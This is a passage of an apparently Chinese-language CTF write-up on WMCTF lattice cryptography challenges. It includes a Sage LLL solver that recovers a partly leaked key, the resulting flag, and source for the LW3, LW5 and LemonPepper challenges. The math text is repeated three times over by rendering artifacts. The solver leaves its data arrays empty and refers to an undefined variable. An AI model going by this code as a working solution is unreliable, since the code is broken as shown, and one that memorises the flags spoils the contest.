4337342732185682149995046884384392099143035562597116814453255157188836395606408153375003404584342070812600880379801960599561396105172991519802949392096959]
# R=[[5437342344417526961447037102420381576182242917002824736531383988448576795401348337669838142255293777506485879415403692176729738237621696959342977281065396, 118207420592466754679295752653401966487038067694232692642557897325071960359432451312279399266748403346434433562012104799520263992802423378954266828804131, 7096197247368703535624516822532525663824053041765748785834200261711792994365801659587654582314309510718479268191354720373426303224114439156530646421389487], [2048337393654342724878996996835462937898615364747266814141518152181142819685131064444737246705773125581643549980403948577060721913752092536246991248488798, 4032915799560554709639638304258383923016302450145031749214368211030759499850002173909365184297695024196808815382820437454460747458506629192382539028901160, 4232871593307892145191764881832084004817150942430800176840205014538991625057835110518374643680800074286367340775128361231313202429848296012489919924979266], [2553386960937591100090865827289064489951927968995578370310341693487902315425241611375327831218812187817696136311487587016400127802098102736127873401818913, 5823670592022005462447151598758745521401539301567430301030393638437006554138239970651467866637510447017480176716140423825242961163243963505222273874838613, 5774084025457416187346689800934856256827564486310334723289121828349816917057440353481035763960569668502226684658505097070668779989218703360744064625684871], [7046572309712543369992700561219588655579833588142366002445356785295649361641707579997338719645976088701747288198545152391667165237528203051491380206476100, 3086411743880543388057778894558929465483005347509988210044202022882123069984407733408405454699097438747656268706316626496116194702187510362704226701362680, 3824920704333716278162115284149190730865231866245771161577917822721893196275454552093227654236325852790896150665403865418453038676291626669950621607864235], [6760618245898750953819376194151632666239738960636983938459565687242233704064651489179662554150497876748082273757875418325340597777457003363001123655534527, 4343397856990866281857795612386217816895468511981051731094731266904611655944226707430233814074001565540730803579725372227013575628572646210241319814714476, 7126011694277861782468567565693664008866580617261568379233477615778205440306291716911745585348838954153812439519950532595352182974188212855768277246923419], [2953923187831173071776186551032070259914505167253362070557203382982396081492190509064486405525934004929672640497574202986456906310807830423216504796476927, 1345669062441589204474792668690191778211085836386374497142860395037294956095491918997725669029150439803057766748915079527876461488078624845798404978671362, 6975771805724338057550497476188442963101655123133481610941634405619501180059972427132933469246923537067484663454770321483398210207386857564548399452193784], [613595431074082703746546668753146025816666490902587228756275516028887275638378432031652661608234989583525385999489844534573227312653028029927921272453512, 4123105910746992373978630252040464408125059102592223292674058753777019714209155710896007043366563874898777820917476610249503568925138753611543704471760303, 989555937865263901715230959831678853496396994080634488540356871394920097958240471950255879798889334377502384605373832255522749450694078070958912976709214], [5535837862012327812765107969360670846116191751375838521859633639946929019321243840486291205554534270213183060274542457089991919161794065714297577071253492, 2217022003356883793255174224244083193207752640022692463419248286782028965975927441224003452590436406144452759467937867082143500151445862797223973537424326, 4169012965258555766659454909927125486691566973583123755296718808398491419295598806865374588756721952326039465076613735671092746736038930739233766233317746], [2460973952017922432127354291027776825014962112677929880673566789249322210046943034298740329681812324994822480424953136978723367413424675867422535483400994, 6525560390886316331291464628669910149125483607726248566635546904534294626062586662528213108239725365594595677881216065984903337839878980240035564934046552, 5267455846476800778837810675968652912499902190539148131941469838044707979168868352552242860860469415418625601143261920057498327632704722410629571902757207], [2836101201606404086963674515196242099981794676200180367684860793033271859982764426617335526949325589855895823167197136257361757221153866636871210172909499, 2905746791428321890819637325300810834453495282574466482434863215508033662223795925912808993026408194967015679126821486382496994000126841698935066307107806, 6179734411062461009407000122687973511105948755170244204181450729410647901986426188970783453277592832386486628788023466433324078852891442496360969724173650]]
# gift=[841309, 840]
```

`split_master()`与上一题一样

- 将`512位`的`key`分割成**5段**，长度分别为**182, 20, 200, 10, 100位**
- 返回**第2段**（索引为1，长度20位）和**第4段**（索引为3，长度10位）对应的两个整数

因此，我们拿到了`key`的**部分信息**`gift=[841309, 840]`

接着又生成了**10组数据**

Bi≡Ai∗key+si(modp)B_{i}\equiv A_{i}*key+s_{i}\pmod pBi​≡Ai​∗key+si​(modp)
si≡(Ri,0∗ki,0+Ri,1∗ki,1+Ri,2∗ki,2)(modp)s_{i}\equiv (R_{i,0}*k_{i,0}+R_{i,1}*k_{i,1}+R_{i,2}*k_{i,2})\pmod psi​≡(Ri,0​∗ki,0​+Ri,1​∗ki,1​+Ri,2​∗ki,2​)(modp)
k0∈[1,264]k_{0}\in [1,2^{64}]k0​∈[1,264]
k1∈[1,2128]k_{1}\in [1,2^{128}]k1​∈[1,2128]
k2∈[1,2256]k_{2}\in [1,2^{256}]k2​∈[1,2256]

未知数有33个：X0,X2,X4   k0,0,k0,1,k0,2,...,k9,0,k9,1,k9,2未知数有33个：X_{0},X_{2},X_{4}\ \ \ k_{0,0},k_{0,1},k_{0,2},...,k_{9,0},k_{9,1},k_{9,2}未知数有33个：X0​,X2​,X4​   k0,0​,k0,1​,k0,2​,...,k9,0​,k9,1​,k9,2​
已知的数据为：p,A,B,R已知的数据为：p,A,B,R已知的数据为：p,A,B,R
kknow=(gift1<<100)+(gift0<<310)k_{know}=(gift_{1}<<100)+(gift_{0}<<310)kknow​=(gift1​<<100)+(gift0​<<310)

key=kknow+(X0<<330)+(X2<<110)+X4key=k_{know}+(X_{0}<<330)+(X_{2}<<110)+X_{4}key=kknow​+(X0​<<330)+(X2​<<110)+X4​

(Ai⋅2330)⋅X0+(Ai⋅2110)⋅X2+Ai⋅X4+si≡Ci(modp)(A_{i}\cdot 2^{330})\cdot X_{0}+(A_{i}\cdot 2^{110})\cdot X_{2}+A_{i}\cdot X_{4}+s_{i}\equiv C_{i}\pmod p(Ai​⋅2330)⋅X0​+(Ai​⋅2110)⋅X2​+Ai​⋅X4​+si​≡Ci​(modp)
Ci≡Bi−Ai⋅kknow(modp)C_{i}\equiv B_{i}-A_{i}\cdot k_{know}\pmod pCi​≡Bi​−Ai​⋅kknow​(modp)

(Ai⋅2330)⋅X0+...+Ri,2∗ki,2−p⋅mi−Ci⋅z=0(A_{i}\cdot 2^{330})\cdot X_{0}+...+R_{i,2}*k_{i,2}-p\cdot m_{i}-C_{i}\cdot z=0(Ai​⋅2330)⋅X0​+...+Ri,2​∗ki,2​−p⋅mi​−Ci​⋅z=0

v=(X0,X2,X4,k0,0,k0,1,k0,2,...,k9,2,m0,...,m9,z)v=(X_{0},X_{2},X_{4},k_{0,0},k_{0,1},k_{0,2},...,k_{9,2},m_{0},...,m_{9},z)v=(X0​,X2​,X4​,k0,0​,k0,1​,k0,2​,...,k9,2​,m0​,...,m9​,z)
向量v的维度为3+30+10+1=44，前33个分量都属于小整数，最后一个分量z为1向量v的维度为3+30+10+1=44，前33个分量都属于小整数，最后一个分量z为1向量v的维度为3+30+10+1=44，前33个分量都属于小整数，最后一个分量z为1

我们构造这样的一个10∗44的矩阵M，使得M∗vT=0我们构造这样的一个10*44的矩阵M，使得M*v^{T}=0我们构造这样的一个10∗44的矩阵M，使得M∗vT=0
那么，要如何利用LLL算法找到正确的v呢？那么，要如何利用LLL算法找到正确的v呢？那么，要如何利用LLL算法找到正确的v呢？

kernel_basis=M.right_kernel()，得到M的右核(也称为零空间、解空间)，即满足mv=0的向量v集合kernel\_basis = M.right\_kernel()，得到M的右核(也称为零空间、解空间)，即满足mv=0的向量v集合kernel_basis=M.right_kernel()，得到M的右核(也称为零空间、解空间)，即满足mv=0的向量v集合

我们需要在众多的向量中，找到那个唯一满足我们要求的v我们需要在众多的向量中，找到那个唯一满足我们要求的v我们需要在众多的向量中，找到那个唯一满足我们要求的v
K=kernel_basis.basis_matrix()，将抽象的解空间转换为可直接操作的基矩阵KK = kernel\_basis.basis\_matrix()，将抽象的解空间转换为可直接操作的基矩阵KK=kernel_basis.basis_matrix()，将抽象的解空间转换为可直接操作的基矩阵K

K_scaled=K∗diagonal_matrix(W)，K右乘一个对角矩阵W，实现加权缩放K\_scaled = K * diagonal\_matrix(W)，K右乘一个对角矩阵W，实现加权缩放K_scaled=K∗diagonal_matrix(W)，K右乘一个对角矩阵W，实现加权缩放
其实就是配平，使得LLL算法能准确找到最短向量其实就是配平，使得LLL算法能准确找到最短向量其实就是配平，使得LLL算法能准确找到最短向量
mi有512bits，所以这里需要给每个分量加个权重使其达到512bitsm_{i}有512bits，所以这里需要给每个分量加个权重使其达到512bitsmi​有512bits，所以这里需要给每个分量加个权重使其达到512bits

然后检查一下规约出的最短向量是否是我们精确缩放的，如果是缩放回去然后检查一下规约出的最短向量是否是我们精确缩放的，如果是缩放回去然后检查一下规约出的最短向量是否是我们精确缩放的，如果是缩放回去
并且确保最后一个分量一定是1，如此就找到了正确的向量v并且确保最后一个分量一定是1，如此就找到了正确的向量v并且确保最后一个分量一定是1，如此就找到了正确的向量v

```py
# sage
from Crypto.Util.number import *
from hashlib import md5

p = 7159749741429322755131240146118071759513715820993285825839372472474407666017557572129271731613358007058734527689330441569348431807180112353088919340436347
A =
B =
R =
gift = [841309, 840]

K_known = (gift[1] << 100) + (gift[0] << 310)
C = [(B[i] - A[i] * K_known) % p for i in range(10)]

num_x_parts = 3
num_k_per_eq = 3
num_eqs = 10
num_x_vars = num_x_parts
num_k_vars = num_k_per_eq * num_eqs
num_m_vars = num_eqs
num_z_vars = 1
num_total_vars = num_x_vars + num_k_vars + num_m_vars + num_z_vars

M = matrix(ZZ, num_eqs, num_total_vars)

for i in range(num_eqs):
    M[i, 0] = A[i] * (2**330)
    M[i, 1] = A[i] * (2**110)
    M[i, 2] = A[i]
    for j in range(num_k_per_eq):
        M[i, num_x_vars + i * num_k_per_eq + j] = R[i][j]
    M[i, num_x_vars + num_k_vars + i] = -p
    M[i, num_x_vars + num_k_vars + num_m_vars] = -C[i]

kernel_basis = M.right_kernel()
K = kernel_basis.basis_matrix()

W = [1] * num_total_vars
scaling_factor = 2**512

W[0] = scaling_factor // (2**182)  # X0
W[1] = scaling_factor // (2**200)  # X2
W[2] = scaling_factor // (2**100)  # X4

for i in range(num_eqs):
    W[num_x_vars + i*num_k_per_eq + 0] = scaling_factor // (2**64)  # k_i,0
    W[num_x_vars + i*num_k_per_eq + 1] = scaling_factor // (2**128)  # k_i,1
    W[num_x_vars + i*num_k_per_eq + 2] = scaling_factor // (2**256)  # k_1,2

W[num_x_vars + num_k_vars + num_m_vars] = scaling_factor  # z

K_scaled = K * diagonal_matrix(W)
LLL_scaled_basis = K_scaled.LLL()

shortest_vec_scaled = LLL_scaled_basis[0]

is_exact = all(shortest_vec_scaled[j] % W[j] == 0 for j in range(num_total_vars))

if not is_exact:
    print("[-] The shortest vector could not be unscaled perfectly. This is unexpected.")
    print("[-] Check weights or problem formulation.")
else:
    shortest_vec = vector([shortest_vec_scaled[j] // W[j] for j in range(num_total_vars)])
    z = shortest_vec[-1]
    if abs(z) == 1:
        X0 = sol_vec[0]
        X2 = sol_vec[1]
        X4 = sol_vec[2]
        if 0 <= X0 < 2**182 and 0 <= X2 < 2**200 and 0 <= X4 < 2**100:
            print("[+] Found a valid solution vector!")
            key_reconstructed = K_known + (X0 << 330) + (X2 << 110) + X4
            key_str = str(key_reconstructed)
            flag_hash = md5(key_str.encode()).hexdigest()
            flag = "WMCTF{" + flag_hash + "}"
            print(f"[+] Flag: {flag}")
        else:
            print("[-] Shortest vector found, but its components are out of bounds.")
    else:
        print(f"[-] Shortest vector's z component is {z}, not +/-1.")
# WMCTF{ed27074de5c476e67328e04b6e27a5b8}
```

还有别的打法，见[糖醋小鸡块师傅的博客](https://tangcuxiaojikuai.xyz/post/b852ef1b.html)

## LW3* | 1 solved

```py
from random import choice, sample
from Crypto.Cipher import AES
from hashlib import md5
from secret import flag

m, n = 90, 64
p = 1048583

E = sample(range(1, p), 3)
s = random_vector(Zmod(p), n)
A = random_matrix(Zmod(p), m, n)
e = vector(Zmod(p), [choice(E) for i in range(m)])
b = A*s + e

print("🎁 :", E + A.list() + b.list())
print("🚩 :", AES.new(key=md5((str(s)).encode()).digest(), nonce=b"Tiffany", mode=AES.MODE_CTR).encrypt(flag))
```

这题与`Hitcon2025 BabyLWE`极其相似(虽然当时也没参加)，维度更小而且`E`也给出了

不过参考调试了一下午都没能打出来……

> Reference
> <https://tangcuxiaojikuai.xyz/post/e7cc42f8.html>
> <https://tangcuxiaojikuai.xyz/post/94c7e291.html>
> <https://huangx607087.online/2025/04/06/NSSCTFEasyMod/#5-easyModX>
> [https://github.com/maple3142/My-CTF-Challenges/tree/d72de5b90c68a25d94feeca0cdff3f8bdbdae4ab/HITCON CTF 2025/BabyLWE](https://github.com/maple3142/My-CTF-Challenges/tree/d72de5b90c68a25d94feeca0cdff3f8bdbdae4ab/HITCON%20CTF%202025/BabyLWE)
> <https://connor-mccartney.github.io/cryptography/other/HITCON2025>

后续是，继续看[糖醋小鸡块师傅的博客](https://tangcuxiaojikuai.xyz/post/b852ef1b.html)吧

## LW5** | 0 solved

```py
from Crypto.Cipher import AES
from ast import literal_eval
from random import choice
from hashlib import md5
from secret import flag

def check(E):
    assert len(set([_ % p for _ in E])) == 5
    L = block_matrix(ZZ, [
        [Matrix(ZZ, E)],
        [Matrix(ZZ, [1]*5)],
        [p]
    ])
    E_ = L.LLL()[3]
    return max([abs(_) for _ in E_]) > 1337 and min([abs(_) for _ in E_]) > 337

p = 1048583
E = literal_eval(input("your error plz :)"))
assert check(E)

m, n = 90, 56
s = random_vector(Zmod(p), n)
A = random_matrix(Zmod(p), m, n)
e = vector(Zmod(p), [choice(E) for i in range(m)])
b = A*s + e

print("🎁 :", A.list() + b.list())
print("🚩 :", AES.new(key=md5((str(s)).encode()).digest(), nonce=b"Tiffany", mode=AES.MODE_CTR).encrypt(flag))
```

这里就需要精心构造出满足条件的`E`，感觉不太有希望，直接不看了

## LemonPepper** | 1 solved

```py
from random import randrange
from Crypto.Util.number import getPrime

with open('flag.txt') as f:
    FLAG = f.read().strip()

class flavorings:
    def __init__(self, p, l):
        self.l, self.p = l, p
        self.state = [randrange(p) for i in range(l)]
        self.a = [randrange(128) for i in range(l)]
    def __next__(self):
        s = choice([sum(self.state[i] ^ d * self.a[i] for i in range(self.l)) % self.p for d in range(1, 4)])
        self.state = [s] + self.state[:-1]
        return s

class LemonPepper:
    def __init__(self, q, t, e1, e2, p, l):
        self.q, self.t, self.e1, self.e2 = q, t, e1, e2
        self.mcg = flavorings(p, l)
    def Lemon(self):
        q, t, e1, e2 = self.q, self.t, self.e1, self.e2
        R.<x> = PolynomialRing(Zmod(q ^ e2))
        roots = [randrange(q ^ (e2-e1)) + sum(next(self.mcg) * q ^ (i + t) for i in range(e1))] + [randrange(q ^ e2) for i in range(t - 1)]
        return randrange(q ^ e2) * prod([(x - root) ^ choice(range(2,5)) for root in roots])
    def Pepper(self):
        q, t, e = self.q, self.t, self.e2
        R.<x> = PolynomialRing(Zmod(q ^ e))
        roots = [next(self.mcg) * q ^ 130 + randrange(q ^ 130) + randrange(q ^ 70) * q ^ 131 for i in range(t)]
        return randrange(q ^ e) * prod([(x - root) * (x - root - q ^ t) for root in roots]) * prod([x - root - q ^ 40 for root in sample(roots, 2)])

print('''💀 ORDER INCOMING!
"25-min RUSH RECIPE: 7x🍋 CUPS + 3x🌶️ DASHES! COOK NOW!"
⏱️ 24:59... 24:58...''')

__import__("signal").alarm(1500)

p, l = 257, 25
q, t, e1, e2 = 27658548947, 30, 135, 165
lemonpepper = LemonPepper(q, t, e1, e2, p, l)

print("🍋 Precision Zest Injection!")
for i in range(7):
    print(lemonpepper.Lemon().list())

print("🌶️ Chaotic Spark Ignition!")
for i in range(3):
    print(lemonpepper.Pepper().list())

print("SHOVE PLATES INTO PORTAL! 🛸🍽️ VALIDATE 🍋🌶️ COMBO OR KITCHEN MELTDOWN! 💣💥")
assert [int(i) for i in input("> ").split(',')] == lemonpepper.mcg.state

print(f"🍋🌶️ CHAOS COMBO! +500 EXTREME POINTS! ⚡💥 MUTANT FLAVOR UNLOCKED! {FLAG}")
```

这题也没看，留个附件在这
